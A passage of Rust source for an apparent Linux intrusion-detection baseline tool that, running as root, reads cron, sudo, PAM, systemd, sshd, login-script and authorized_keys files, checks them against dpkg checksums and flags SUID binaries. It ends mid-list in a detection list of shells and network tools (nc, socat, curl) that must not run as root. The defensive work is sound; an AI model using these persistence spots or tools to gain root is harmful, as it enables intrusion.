fn folder(path: &str) -> String {
    if path.starts_with(MEMFD) {
        return "memory, without a file on the disk".to_string();
    }
    if in_shared_memory(path) {
        return "/dev/shm, a folder in RAM".to_string();
    }
    let top = TEMP.iter().find(|d| path.starts_with(**d)).map_or("/dev", |d| d.trim_end_matches('/'));
    if is_hidden_in_temp(path) { format!("a hidden folder in {}", top) } else { top.to_string() }
}

// ---------------------------------------------------------------------------------------------------------------------
// Files that start something, or decide who may do what
// ---------------------------------------------------------------------------------------------------------------------

/// What a file is for. The baseline keeps those of `is_kept`; the others are only searched for suspicious commands.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Area {
    Sudo,
    Cron,
    Unit,
    Boot,
    Pam,
    Preload,
    /// The configuration of the SSH server: it can name another file or program that says whose key is good.
    Sshd,
    /// `at`: runs once.
    Once,
    /// Runs at every login, for everybody.
    Login,
    /// Somebody's own `.bashrc` and the like.
    Home,
    /// Settings that a service, or the script that starts it, reads.
    Settings,
}

const CRON_FOLDERS: &[&str] = &["/etc/cron.d/", "/etc/cron.hourly/", "/etc/cron.daily/", "/etc/cron.weekly/", "/etc/cron.monthly/"];
/// One file per account, which writes it with `crontab`.
const CRONTABS: &str = "/var/spool/cron/crontabs/";
/// What `at` runs once. Every account can put something there.
const AT_JOBS: &str = "/var/spool/cron/atjobs/";
/// Programs and scripts that systemd starts at every boot.
const BOOT_FOLDERS: &[&str] = &["/etc/init.d/", "/etc/systemd/system-generators/"];
const SSHD_CONFIG: &str = "/etc/ssh/sshd_config";
/// The package copies this one there: only a server where somebody changed it has a configuration of its own.
const SSHD_CONFIG_SHIPPED: &str = "/usr/share/openssh/sshd_config";
const LOGIN_FILES: &[&str] =
    &["/etc/profile", "/etc/bash.bashrc", "/etc/environment", "/etc/ssh/sshrc", "/etc/zsh/zshenv", "/etc/zsh/zshrc"];
const HOME_FILES: &[&str] = &[
    "/.bashrc",
    "/.bash_aliases",
    "/.profile",
    "/.bash_profile",
    "/.bash_login",
    "/.bash_logout",
    "/.zshenv",
    "/.zshrc",
    "/.zprofile",
    "/.zlogin",
    "/.zlogout",
    "/.config/fish/config.fish",
    "/.ssh/rc",
];
const SETTINGS: &str = "/etc/default/";
/// Where systemd looks for units besides the folders of the packages.
const UNIT_FOLDERS: &[&str] = &[
    "/etc/systemd/system",
    "/etc/systemd/system.control",
    "/etc/systemd/system.attached",
    "/etc/systemd/user",
    "/usr/local/lib/systemd/system",
    "/usr/local/lib/systemd/user",
];
/// The same for the services of an account, in its home folder.
const HOME_UNITS: &[&str] = &["/.config/systemd/user", "/.config/systemd/user.control", "/.local/share/systemd/user"];

impl Area {
    /// `more_sudo`: files and folders that the sudo rules include from elsewhere.
    pub fn of(path: &str, more_sudo: &[String]) -> Option<Self> {
        let within = |folders: &[&str]| folders.iter().any(|d| path.starts_with(d));
        if path == PRELOAD {
            Some(Area::Preload)
        } else if path == "/etc/rc.local" || within(BOOT_FOLDERS) {
            Some(Area::Boot)
        } else if matches!(path, "/etc/sudoers" | "/etc/sudoers-rs")
            || within(&["/etc/sudoers.d/"])
            || more_sudo.iter().any(|m| path.strip_prefix(m.as_str()).is_some_and(|r| r.is_empty() || r.starts_with('/')))
        {
            Some(Area::Sudo)
        } else if matches!(path, "/etc/crontab" | "/etc/anacrontab") || within(CRON_FOLDERS) || within(&[CRONTABS]) {
            Some(Area::Cron)
        } else if within(&[AT_JOBS]) {
            Some(Area::Once)
        } else if within(&["/etc/pam.d/"]) {
            Some(Area::Pam)
        } else if path == SSHD_CONFIG || within(&["/etc/ssh/sshd_config.d/"]) {
            Some(Area::Sshd)
        } else if ["/systemd/system", "/systemd/user"]
            .iter()
            .any(|d| path.split_once(d).is_some_and(|(_, rest)| ["/", ".control/", ".attached/"].iter().any(|end| rest.starts_with(end))))
        {
            Some(Area::Unit)
        } else if LOGIN_FILES.contains(&path) || within(&["/etc/profile.d/", "/etc/update-motd.d/"]) {
            Some(Area::Login)
        } else if HOME_FILES.iter().any(|f| path.ends_with(f)) {
            Some(Area::Home)
        } else if within(&[SETTINGS]) {
            Some(Area::Settings)
        } else {
            None
        }
    }

    fn is_kept(self) -> bool {
        matches!(self, Area::Sudo | Area::Cron | Area::Unit | Area::Boot | Area::Pam | Area::Preload | Area::Sshd)
    }

    fn label(self) -> &'static str {
        match self {
            Area::Sudo => "sudo rules",
            Area::Cron => "cron",
            Area::Unit => "service",
            Area::Boot => "boot script",
            Area::Pam => "login rules (PAM)",
            Area::Preload => "library for every program",
            Area::Sshd => "SSH server",
            Area::Once => "at job",
            Area::Login | Area::Home => "login script",
            Area::Settings => "settings of a service",
        }
    }
}

/// Is a file with this name used at all? sudo, cron and run-parts skip names with a dot in them, systemd takes only its
/// own endings, and packages leave the version of the other side as `x.dpkg-dist` next to a changed file.
fn is_used(path: &str, area: Area) -> bool {
    const UNITS: &[&str] = &["service", "timer", "socket", "path", "mount", "automount", "target", "swap", "slice", "conf"];
    let name = base(path);
    match area {
        Area::Sudo if path.starts_with("/etc/sudoers.d/") => !name.contains('.') && !name.ends_with('~'),
        Area::Cron if path.starts_with("/etc/cron.") => name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-'),
        Area::Boot => !name.contains(".dpkg-") && !name.contains(".ucf-") && name != "README",
        Area::Settings => !name.contains(".dpkg-") && !name.contains(".ucf-"),
        Area::Unit => name.rsplit_once('.').is_some_and(|(_, end)| UNITS.contains(&end)),
        Area::Pam => !name.contains(".dpkg-") && !name.contains(".ucf-") && !name.contains(".pam-") && !name.ends_with(['~', '#']),
        _ => true,
    }
}

/// A file as root sees it.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct File {
    pub path: String,
    /// When it (or its owner or permissions) was last changed: `2026-12-24 21:10`, local time.
    pub date: String,
    pub md5: String,
    /// Where it points to, for a link.
    pub link: Option<String>,
    pub content: String,
}

#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct Collected {
    pub files: Vec<File>,
    /// Too long to read: far longer than any of these files needs to be, and a good place to hide a line in.
    pub too_long: Vec<String>,
    /// Files with a line break in their name, or with something that is no text, as they can be shown. Left out: nothing
    /// here needs that, it could make up lines in every list, and two of them can look the same.
    pub odd_names: Vec<String>,
    /// They are there and not empty, but could not be read. Or not even root may look whether they are there: a home folder
    /// on another server, or one that an account made itself (FUSE).
    pub unread: Vec<String>,
    /// Nothing was cut: neither by the time, nor because there was too much.
    pub complete: bool,
}

impl Collected {
    fn add(&mut self, part: Collected) {
        let known: BTreeSet<String> = self.files.iter().map(|f| f.path.clone()).collect();
        self.files.extend(part.files.into_iter().filter(|f| !known.contains(&f.path)));
        self.too_long.extend(part.too_long);
        self.odd_names.extend(part.odd_names);
        self.unread.extend(part.unread);
        self.complete &= part.complete;
    }
}

/// How much is read in one go, at most. What an account may write can be as long, as many and as slow as it likes: that
/// must not keep sq from reading the rest.
#[derive(Debug, Clone, Copy)]
struct Limits {
    seconds: u32,
    files: usize,
    /// KB of one file
    file: u32,
    /// MB of all of them
    all: u32,
}

/// Files only root can write; the login scripts, jobs and services of an account; and its keys, of which a git server has
/// thousands.
const OF_SYSTEM: Limits = Limits { seconds: 15, files: 5_000, file: 8_192, all: 32 };
const OF_ACCOUNT: Limits = Limits { seconds: 3, files: 500, file: 256, all: 2 };
const KEYS_OF_ACCOUNT: Limits = Limits { seconds: 3, files: 500, file: 8_192, all: 9 };

impl Limits {
    /// For many accounts at once.
    fn of_all(self) -> Self {
        Limits { seconds: 10, files: 4 * self.files, all: 4 * self.all, ..self }
    }
}

/// The files that match the patterns `$4…`: size, date, checksum, link target and content. `$1`: how many there may be,
/// `$2`: KB of one, `$3`: bytes of all. An empty IFS keeps a path with a space in one piece, while the wildcards still
/// work. In the content each file starts with a line with its path, which begins with a `/`; its own lines have a space in
/// front. The last one may have no line break at its end, so one follows. A file of the kernel (`/proc/kmsg`, which never
/// ends) has no size: it is not opened. `find` complains about each path it could not look at.
const COLLECT: &str = r#"files=$1; kb=$2; bytes=$3; shift 3
IFS=; nl='
'; set -- $@; all="$*"
{ [ $# -gt "$files" ] || [ ${#all} -gt 1000000 ] || {
find -L "$@" -maxdepth 0 -type f -path "*$nl*" -printf 'odd\t%p\0' | tr '\n\0' '?\n'
LC_ALL=C find -L "$@" -maxdepth 0 -false 2>&1 | sed -n "/: \(No such file or directory\|Not a directory\|Too many levels of symbolic links\|File name too long\)\$/d
  s/^[^:]*: '\(.*\)': [^']*\$/denied\t\1/p"
find -L "$@" -maxdepth 0 -type f ! -path "*$nl*" -size "-$((kb + 1))k" -printf 'stat\t%s\t%CY-%Cm-%Cd %CH:%CM\t%p\n'
find -L "$@" -maxdepth 0 -type f ! -path "*$nl*" -size "+${kb}k" -printf 'long\t%p\n'
find "$@" -maxdepth 0 -type l ! -path "*$nl*" -printf 'link\t%p\t%l\0' | tr '\n\0' '?\n'
find -L "$@" -maxdepth 0 -type f ! -path "*$nl*" -size +0 -size "-$((kb + 1))k" -print0 | xargs -0 -r md5sum -- | sed 's/^/md5\t/'
find -L "$@" -maxdepth 0 -type f ! -path "*$nl*" -size +0 -size "-$((kb + 1))k" -print0 | xargs -0 -r sh -c 'sed -s "1F; s/^/ /" -- "$@"; echo' sh
echo @@end; }; } | head -c "$bytes""#;

/// A line of `md5sum` or `sha256sum`: the checksum and the path. When the path has a backslash in it, the line starts with
/// one and the path has two.
fn checksum_line(line: &str) -> Option<(String, String)> {
    let (sum, path) = line.split_once("  ")?;
    Some(match sum.strip_prefix('\\') {
        Some(sum) => (sum.to_string(), path.replace("\\\\", "\\")),
        None => (sum.to_string(), path.to_string()),
    })
}

/// `/home/m\303\274ller/it\'s` → the path that `find` means in its complaint.
fn unescaped(text: &str) -> String {
    let mut out: Vec<u8> = Vec::new();
    let mut rest = text.as_bytes();
    while let Some((c, more)) = rest.split_first() {
        let number = more.get(..3).filter(|d| *c == b'\\' && d.iter().all(|d| (b'0'..b'8').contains(d)));
        let number = number.and_then(|d| u8::from_str_radix(std::str::from_utf8(d).ok()?, 8).ok());
        let (byte, after) = match (number, more.split_first()) {
            (Some(number), _) => (number, &more[3..]),
            (None, Some((next, more))) if *c == b'\\' => (if *next == b'n' { b'?' } else { *next }, more),
            _ => (*c, more),
        };
        out.push(byte);
        rest = after;
    }
    String::from_utf8_lossy(&out).to_string()
}

pub fn parse_collected(out: &str) -> Collected {
    let mut c = Collected::default();
    let mut stat: BTreeMap<&str, (&str, bool)> = BTreeMap::new();
    let mut content: BTreeMap<&str, String> = BTreeMap::new();
    let mut open: Option<(&str, String)> = None;
    let mut md5: HashMap<String, String> = HashMap::new();
    let mut link: HashMap<&str, &str> = HashMap::new();
    for line in out.split('\n') {
        if let Some(text) = line.strip_prefix(' ') {
            if let Some((_, all)) = &mut open {
                all.push_str(text);
                all.push('\n');
            }
        } else if line.starts_with('/') {
            content.extend(open.replace((line, String::new())));
        } else if line == "@@end" {
            c.complete = true;
        } else if let Some((tag, rest)) = line.split_once('\t') {
            match (tag, rest.split_once('\t')) {
                ("stat", Some((size, rest))) => {
                    if let Some((date, path)) = rest.split_once('\t') {
                        stat.entry(path).or_insert((date, size == "0"));
                    }
                }
                ("link", Some((path, target))) => drop(link.insert(path, target)),
                ("md5", _) => md5.extend(checksum_line(rest).map(|(sum, path)| (path, sum))),
                ("long", _) => c.too_long.push(rest.to_string()),
                ("odd", _) => c.odd_names.push(rest.to_string()),
                ("denied", _) => c.unread.push(unescaped(rest)),
                _ => {}
            }
        }
    }
    // the last file may have been cut in the middle: half of it would look as if somebody had taken lines out
    if c.complete {
        content.extend(open);
    }
    for (path, (date, empty)) in stat {
        // what is no text was replaced by one character: another name can look the same
        if path.contains(char::REPLACEMENT_CHARACTER) {
            c.odd_names.push(path.to_string());
            continue;
        }
        let text = content.remove(path);
        if text.is_none() && !empty {
            c.unread.push(path.to_string());
            continue;
        }
        c.files.push(File {
            path: path.to_string(),
            date: date.to_string(),
            md5: md5.remove(path).unwrap_or_default(),
            link: link.get(path).map(|target| resolve(path, target)),
            content: text.unwrap_or_default(),
        });
    }
    c
}

/// The full path of a link's target.
fn resolve(link: &str, target: &str) -> String {
    let start = if target.starts_with('/') { "" } else { link.rsplit_once('/').map_or("", |(dir, _)| dir) };
    let mut parts: Vec<&str> = Vec::new();
    for part in start.split('/').chain(target.split('/')) {
        match part {
            "" | "." => {}
            ".." => {
                parts.pop();
            }
            part => parts.push(part),
        }
    }
    format!("/{}", parts.join("/"))
}

/// Read files as root.
fn collect(patterns: &[String], limits: Limits) -> Collected {
    let patterns: Vec<String> = patterns.iter().filter(|p| p.starts_with('/')).cloned().collect();
    if patterns.is_empty() {
        return Collected { complete: true, ..Collected::default() };
    }
    let most = [limits.files + patterns.len(), limits.file as usize, limits.all as usize * 1_048_576].map(|n| n.to_string());
    parse_collected(&read_script(COLLECT, &[&most, patterns.as_slice()].concat(), limits.seconds).0)
}

/// The patterns of the files that belong to one account: it can write them.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
struct Own {
    account: String,
    /// Login scripts, services and the crontab.
    scripts: Vec<String>,
    keys: Vec<String>,
}

/// In the place of an account: the jobs of `at`, which all accounts put into one folder.
const AT: &str = "at jobs";

/// `loginctl enable-linger`: the services of this account start with the server, also when nobody can log in with it.
fn lingers(account: &str) -> bool {
    Path::new(LINGERING).join(account.replace('\\', "\\\\")).exists()
}

/// A file for each account whose services start with the server.
const LINGERING: &str = "/var/lib/systemd/linger";

/// The patterns of all files that are read: those that only root can write, and those of each account.
fn patterns(people: &[PasswdEntry], key_files: &BTreeMap<String, String>, lingers: &dyn Fn(&str) -> bool) -> (Vec<String>, Vec<Own>) {
    let mut system: Vec<String> =
        [PRELOAD, "/etc/rc.local", "/etc/sudoers", "/etc/sudoers-rs", "/etc/sudoers.d/*", "/etc/crontab", "/etc/anacrontab"]
            .into_iter()
            .chain(LOGIN_FILES.iter().copied())
            .chain(["/etc/pam.d/*", "/etc/profile.d/*.sh", "/etc/update-motd.d/*", SSHD_CONFIG, "/etc/ssh/sshd_config.d/*.conf"])
            .map(String::from)
            .collect();
    system.extend(CRON_FOLDERS.iter().chain(BOOT_FOLDERS).chain(&[SETTINGS]).map(|d| format!("{}*", d)));
    let units = |folder: String| [format!("{}/*", folder), format!("{}/*/*", folder)];
    system.extend(UNIT_FOLDERS.iter().flat_map(|d| units(d.to_string())));
    let mut own = vec![Own { account: AT.to_string(), scripts: vec![format!("{}*", AT_JOBS)], keys: Vec::new() }];
    let mut homes: BTreeSet<&str> = BTreeSet::new();
    // root first: an account that shares a home folder with root has no say in it
    let mut list: Vec<&PasswdEntry> = people.iter().collect();
    list.sort_by_key(|p| (p.uid != 0, !p.has_login_shell()));
    for p in list {
        let mut scripts = vec![exactly(&format!("{}{}", CRONTABS, p.name))];
        let home = p.home.trim_end_matches('/');
        if (p.has_login_shell() || lingers(&p.name)) && !home.is_empty() && homes.insert(home) {
            let home = exactly(home);
            // without a shell nothing reads them
            let of_shell = HOME_FILES.iter().filter(|_| p.has_login_shell());
            scripts.extend(of_shell.map(|f| format!("{}{}", home, f)));
            scripts.extend(HOME_UNITS.iter().flat_map(|d| units(format!("{}{}", home, d))));
        }
        let keys: Vec<String> = key_files.iter().filter(|(_, account)| **account == p.name).map(|(path, _)| exactly(path)).collect();
        if p.uid == 0 {
            system.extend(scripts.into_iter().chain(keys));
        } else {
            own.push(Own { account: p.name.clone(), scripts, keys });
        }
    }
    (system, own)
}

/// Reads files by pattern, within these limits.
type Reader<'a> = &'a dyn Fn(&[String], Limits) -> Collected;

/// The files of all accounts, and the accounts whose files could not be read to the end. Many accounts at once take no
/// longer than one. Only when that does not get to the end it goes one by one, to find the account that is the reason.
fn collect_own(own: &[Own], read: Reader) -> (Collected, BTreeSet<String>) {
    /// Accounts in one go, and seconds for the way one by one.
    const AT_ONCE: usize = 200;
    const PATIENCE: u64 = 60;
    let began = std::time::Instant::now();
    let mut all = Collected { complete: true, ..Collected::default() };
    let mut unread: BTreeSet<String> = BTreeSet::new();
    /// The list one round is about.
    type List = fn(&Own) -> &Vec<String>;
    let kinds: [(List, Limits); 2] = [(|o| &o.scripts, OF_ACCOUNT), (|o| &o.keys, KEYS_OF_ACCOUNT)];
    for (of, limits) in kinds {
        for some in own.chunks(AT_ONCE) {
            let together = read(&some.iter().flat_map(of).cloned().collect::<Vec<_>>(), limits.of_all());
            if together.complete {
                all.add(together);
                continue;
            }
            for one in some.iter().filter(|o| !of(o).is_empty()) {
                let part = if began.elapsed().as_secs() < PATIENCE { read(of(one), limits) } else { Collected::default() };
                if !part.complete {
                    unread.insert(one.account.clone());
                }
                all.add(Collected { complete: true, ..part });
            }
        }
    }
    (all, unread)
}

/// The key files sshd reads for each account: path → account. Root comes first when accounts share a home folder.
fn key_files(setting: &str, people: &[PasswdEntry]) -> BTreeMap<String, String> {
    let mut list: Vec<&PasswdEntry> = people.iter().collect();
    list.sort_by_key(|p| (p.uid != 0, !p.has_login_shell()));
    let mut files = BTreeMap::new();
    for p in list {
        for token in setting.split_whitespace().filter(|t| *t != "none") {
            let path = token.replace("%h", &p.home).replace("%u", &p.name).replace("%U", &p.uid.to_string()).replace("%%", "%");
            let path = if path.starts_with('/') { path } else { format!("{}/{}", p.home.trim_end_matches('/'), path) };
            files.entry(path).or_insert_with(|| p.name.clone());
        }
    }
    files
}

/// One key of an `authorized_keys` file.
#[derive(Debug, Default, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default)]
pub struct Key {
    pub account: String,
    pub path: String,
    /// `ED25519`, `RSA`, …
    pub kind: String,
    /// `SHA256:…`, as `ssh-keygen -l` prints it.
    pub fingerprint: String,
    pub comment: String,
    /// Checksum of the options in front of it (`from="…"`, `command="…"`); empty without any.
    pub options: String,
}

impl Key {
    /// `ED25519 SHA256:… (lena@laptop)`
    fn label(&self) -> String {
        let comment = if self.comment.is_empty() { String::new() } else { format!(" ({})", printable(&self.comment, 60)) };
        format!("{} {}{}", self.kind, self.fingerprint, comment)
    }

    /// Google Cloud writes a key for each `gcloud compute ssh`, and DigitalOcean one for each login in its console, and
    /// they take it away minutes later: `google-ssh {"userName":"…","expireOn":"2026-12-24T12:05:00+0000"}`, and
    /// `{"os_user":"root","actor_email":"…","expire_at":"2026-12-24T12:05:00Z"}-dotty_ssh`. sshd does not care about that
    /// date, and everybody can write one: a key that is still there an hour later, or has a date far away, stays.
    fn is_short_lived(&self, now: i64) -> bool {
        let marks = [("google-ssh {", "\"expireOn\":\""), ("{\"os_user\":", "\"expire_at\":\"")];
        let date = marks.iter().filter(|(start, _)| self.comment.starts_with(start)).find_map(|(_, mark)| self.comment.split_once(mark));
        let end = date.and_then(|(_, rest)| sys::parse_iso_epoch(rest.split('"').next()?));
        end.is_some_and(|end| (now - HOUR..now + DAY).contains(&end))
    }
}

/// `command="/usr/local/bin/gitea --config=/etc/gitea/app.ini serv key-1",no-pty,…`: Gitea, GitLab and the like add such
/// a line for every key that one of their users uploads. With it nobody gets a shell, as long as that program is the one of
/// the git server.
fn git_program(options: &str) -> Option<String> {
    const PROGRAMS: &str = "gitea forgejo gogs gitlab-shell gitolite-shell";
    let options = ssh_keys::parse_options(options).ok()?;
    let command = options.iter().find(|(name, _)| name == "command").map(|(_, value)| value)?;
    let program = command.split_whitespace().next()?;
    let fits = is_one_of(PROGRAMS, base(program))
        && program.starts_with('/')
        && !in_temp(program)
        && !below(program, "/var/www")
        && !is_hidden(program)
        && !command.contains([';', '|', '&', '$', '`', '<', '>', '(', '\\', '\n']);
    fits.then(|| program.to_string())
}

/// Who owns these programs and every folder on the way to them, links included, and who may write there.
const WAY_TO: &str = r#"for p in "$@"; do namei -l -- "$p"; done; echo @@end"#;

/// The programs that an account can't replace by others, in the answer of `namei`:
/// ```text
/// f: /usr/local/bin/gitea
/// drwxr-xr-x root root  /
/// drwxrwsr-x root staff bin
/// ```
/// `names`: those of the account. `others`: the groups it is not in.
fn out_of_reach(namei: &str, names: &BTreeSet<String>, others: &BTreeSet<&str>) -> BTreeSet<String> {
    let is_safe = |line: &str| match line.split_whitespace().collect::<Vec<_>>()[..] {
        // who can replace a link is up to the folder it lies in
        [mode, owner, _, _, "->", ..] if mode.starts_with('l') => !names.contains(owner),
        [mode, owner, group, _] if mode.len() == 10 && mode.is_ascii() => {
            // in such a folder everybody can only touch what is their own
            let sticky = mode.starts_with('d') && mode.ends_with(['t', 'T']);
            let may_write = |at: usize| mode.as_bytes()[at] == b'w' && !sticky;
            !names.contains(owner) && (!may_write(5) || others.contains(group)) && !may_write(8)
        }
        // it is not there, or nobody may look
        _ => false,
    };
    let mut found: BTreeMap<&str, Option<bool>> = BTreeMap::new();
    let mut program = "";
    let mut lines = namei.lines();
    if lines.next_back() != Some("@@end") {
        return BTreeSet::new();
    }
    for line in lines {
        if let Some(path) = line.strip_prefix("f: ") {
            program = path;
        } else {
            let safe = found.entry(program).or_default();
            *safe = Some(safe.unwrap_or(true) && is_safe(line));
        }
    }
    found.into_iter().filter(|(_, safe)| *safe == Some(true)).map(|(path, _)| path.to_string()).collect()
}

/// The key in a line of an `authorized_keys` file.
fn parse_key(line: &ssh_keys::Parts) -> Option<Key> {
    let ssh_keys::Parts { options, kind, key, comment } = line;
    let sk = if kind.starts_with("sk-") { "-SK" } else { "" };
    let known = ["ed25519", "ecdsa", "rsa", "dss"].into_iter().find(|n| kind.contains(n));
    // the account wrote it: whatever follows `ssh-` goes to a terminal
    let name = known.map_or_else(|| printable(kind, 30), |n| n.to_ascii_uppercase());
    Some(Key {
        kind: format!("{}{}", if name == "DSS" { "DSA" } else { &name }, sk),
        fingerprint: ssh_keys::fingerprint(key.as_deref()?),
        comment: comment.trim().to_string(),
        options: if options.is_empty() { String::new() } else { short_sum(options) },
        ..Key::default()
    })
}

/// The first half of a SHA-256, in hex: enough to notice a change.
fn short_sum(text: &str) -> String {
    Sha256::digest(text.as_bytes()).iter().take(16).map(|b| format!("{:02x}", b)).collect()
}

// ---------------------------------------------------------------------------------------------------------------------
// What the packages installed
// ---------------------------------------------------------------------------------------------------------------------

/// What dpkg knows about the files sq asks for.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct Packages {
    /// The lists were there. Without them everything would look as if no package had brought it.
    known: bool,
    /// Path → its package, and the checksum (MD5) of the file as the package brought it, when the package lists one.
    files: BTreeMap<String, (String, Option<String>)>,
}

/// Who asks for a path, and the package that must (or must not) be its owner.
type Asker<'a> = (&'a str, Option<(bool, &'a str)>);

/// `/usr/bin/su` and `/bin/su` are one file since `/bin` is a link to it, and packages name it either way.
fn short_path(path: &str) -> &str {
    match path.strip_prefix("/usr") {
        Some(rest) if ["/bin/", "/sbin/", "/lib/", "/lib32/", "/lib64/", "/libx32/"].iter().any(|d| rest.starts_with(d)) => rest,
        _ => path,
    }
}

/// A file that a package (or the admin: `:`) moved aside to put its own at that path (`dpkg-divert`).
struct Diversion<'a> {
    from: &'a str,
    to: &'a str,
    package: &'a str,
}

fn parse_diversions(text: &str) -> Vec<Diversion<'_>> {
    let lines: Vec<&str> = text.lines().collect();
    lines.chunks(3).filter(|c| c.len() == 3).map(|c| Diversion { from: c[0], to: c[1], package: c[2] }).collect()
}

/// Checksums of the configuration files, from dpkg's `status`: path → MD5.
fn parse_conffiles(status: &str) -> HashMap<&str, &str> {
    let mut inside = false;
    let mut out = HashMap::new();
    for line in status.lines() {
        if line.starts_with(' ') && inside {
            let mut words = line.split_whitespace();
            if let (Some(path), Some(md5)) = (words.next(), words.next()) {
                out.insert(path, md5);
            }
        } else {
            inside = line.starts_with("Conffiles:");
        }
    }
    out
}

impl Packages {
    /// `lists`: name (`sudo`, `libc6:amd64`) and file list of every package. `md5sums` reads the checksums of one.
    fn find(
        wanted: &BTreeSet<String>,
        lists: impl Iterator<Item = (String, String)>,
        md5sums: &dyn Fn(&str) -> String,
        status: &str,
        diversions: &str,
    ) -> Self {
        let diversions = parse_diversions(diversions);
        let mut asked: HashMap<&str, Vec<Asker>> = HashMap::new();
        for path in wanted {
            let same = |other: &str| short_path(other) == short_path(path);
            let (look, rule) = if let Some(d) = diversions.iter().find(|d| same(d.to)) {
                (d.from, Some((false, d.package)))
            } else {
                (path.as_str(), diversions.iter().find(|d| same(d.from)).map(|d| (true, d.package)))
            };
            asked.entry(short_path(look)).or_default().push((path, rule));
        }
        let mut found = Packages::default();
        let conffiles = parse_conffiles(status);
        for (name, list) in lists {
            found.known |= !list.is_empty();
            let package = name.split(':').next().unwrap_or(&name).to_string();
            let mut mine: HashMap<&str, Vec<&str>> = HashMap::new();
            for line in list.lines() {
                let Some(askers) = asked.get(short_path(line)) else {
                    continue;
                };
                for (path, rule) in askers {
                    if rule.is_none_or(|(must, other)| (package == other) == must) {
                        let md5 = conffiles.get(line).map(|m| m.to_string());
                        found.files.insert(path.to_string(), (package.clone(), md5));
                        mine.entry(short_path(line)).or_default().push(path);
                    }
                }
            }
            if mine.is_empty() {
                continue;
            }
            for line in md5sums(&name).lines() {
                let Some((md5, path)) = line.split_once("  ") else {
                    continue;
                };
                let path = format!("/{}", path);
                for asker in mine.get(short_path(&path)).into_iter().flatten() {
                    if let Some(entry) = found.files.get_mut(*asker) {
                        entry.1 = Some(md5.to_string());
                    }
                }
            }
        }
        found
    }

    fn load(wanted: &BTreeSet<String>) -> Self {
        const INFO: &str = "/var/lib/dpkg/info";
        let read = |path: String| std::fs::read(path).map(|b| String::from_utf8_lossy(&b).to_string()).unwrap_or_default();
        let names: Vec<String> = std::fs::read_dir(INFO)
            .map(|dir| dir.flatten().filter_map(|e| e.file_name().to_str()?.strip_suffix(".list").map(String::from)).collect())
            .unwrap_or_default();
        let lists = names.into_iter().map(|n| (n.clone(), read(format!("{}/{}.list", INFO, n))));
        Packages::find(
            wanted,
            lists,
            &|name| read(format!("{}/{}.md5sums", INFO, name)),
            &read("/var/lib/dpkg/status".to_string()),
            &read("/var/lib/dpkg/diversions".to_string()),
        )
    }

    fn owner(&self, path: &str) -> Option<&str> {
        self.files.get(path).map(|(package, _)| package.as_str())
    }

    /// Is the file with this checksum the one the package brought? `None`: no package, or it lists no checksum.
    fn is_original(&self, path: &str, md5: &str) -> Option<bool> {
        self.files.get(path).and_then(|(_, known)| known.as_ref()).filter(|_| !md5.is_empty()).map(|known| known == md5)
    }

    /// It belongs to a package, and nothing says that it was changed.
    fn brought(&self, path: &str, md5: &str) -> bool {
        self.owner(path).is_some() && self.is_original(path, md5) != Some(false)
    }
}

/// When dpkg worked on which package, from its log: (seconds, local time as if it were UTC; package).
fn parse_dpkg_log(log: &str) -> Vec<(i64, String)> {
    let entries = log.lines().filter_map(|l| {
        let mut words = l.splitn(5, ' ');
        let (day, time, action, package) = (words.next()?, words.next()?, words.next()?, words.next()?);
        let work = matches!(action, "install" | "upgrade" | "configure" | "remove" | "purge");
        let when = work.then(|| sys::parse_iso_epoch(&format!("{} {}", day, time))).flatten()?;
        Some((when, package.split(':').next().unwrap_or(package).to_string()))
    });
    entries.collect()
}

// ---------------------------------------------------------------------------------------------------------------------
// Programs that run with other rights than those of the person who starts them (SUID / SGID)
// ---------------------------------------------------------------------------------------------------------------------

/// A file with a SUID or SGID bit, or a login module (PAM) that belongs to no package.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct Special {
    pub path: String,
    /// `4755`; empty for a login module.
    pub mode: String,
    pub uid: u32,
    pub group: String,
    pub date: String,
    pub sha256: String,
}

impl Special {
    fn suid(&self) -> bool {
        self.uid == 0 && u32::from_str_radix(&self.mode, 8).is_ok_and(|m| m & 0o4000 != 0)
    }

    /// What the baseline keeps of it.
    fn record(&self) -> String {
        format!("{} {}", if self.mode.is_empty() { "module" } else { &self.mode }, self.sha256)
    }

    /// The same for one that a package brought: its content is checked in another place.
    fn rights(&self) -> String {
        format!("{} {}", self.mode, self.group)
    }

    /// Does it lend out more than it did with these rights?
    fn gives_more_than(&self, rights: &str) -> bool {
        let (mode, group) = rights.split_once(' ').unwrap_or((rights, ""));
        let bits = |mode: &str| u32::from_str_radix(mode, 8).unwrap_or(0) & 0o6000;
        bits(&self.mode) & !bits(mode) != 0 || (bits(&self.mode) & 0o2000 != 0 && self.group != group)
    }

    /// `root`, `the group shadow`: whose rights somebody gets who starts it.
    fn lends(&self) -> String {
        if self.suid() { "root".to_string() } else { format!("the group {}", printable(&self.group, 40)) }
    }
}

/// Groups that give more than their own files: a program that lends them out matters.
const STRONG_GROUPS: &[&str] = &["root", "sudo", "shadow", "disk", "kmem", "docker", "adm", "lxd", "libvirt"];

/// Tools that run, read or write anything: no package gives them root's rights, because everybody would be root then.
const GIVES_ROOT: &str = "sh bash dash rbash zsh ksh mksh ash csh tcsh fish busybox python perl ruby php node lua tclsh expect \
    find vim vi view vimdiff rvim rview visudo nano emacs ed ex less more pg cat tac head tail nl cp mv rm dd tee touch truncate \
    install ln link unlink mkdir mknod chmod chown chgrp chroot chattr setfacl \
    awk gawk mawk nawk sed cut sort uniq grep diff cmp comm paste join fold fmt column expand unexpand look shuf split csplit rev \
    strings xxd od hexdump hd base32 base64 basenc uuencode uudecode \
    tar cpio ar zip unzip gzip bzip2 xz zstd rsync scp sftp ssh ssh-keygen ssh-keyscan sshpass curl wget tftp ftp nc ncat netcat \
    socat telnet dig openssl git make cmake gcc g++ cpp cc clang as ld nm readelf objdump objcopy gdb strace ltrace perf nmap \
    tcpdump env nice nohup timeout stdbuf setarch taskset flock ionice time watch xargs script tmux \
    nsenter unshare capsh setcap start-stop-daemon run-parts systemctl systemd-run journalctl docker podman ctr runc kubectl \
    ip nft iptables ss arp sysctl ldconfig kmod modprobe insmod debugfs dmsetup losetup sqlite3 mysql psql jq date wc file iconv \
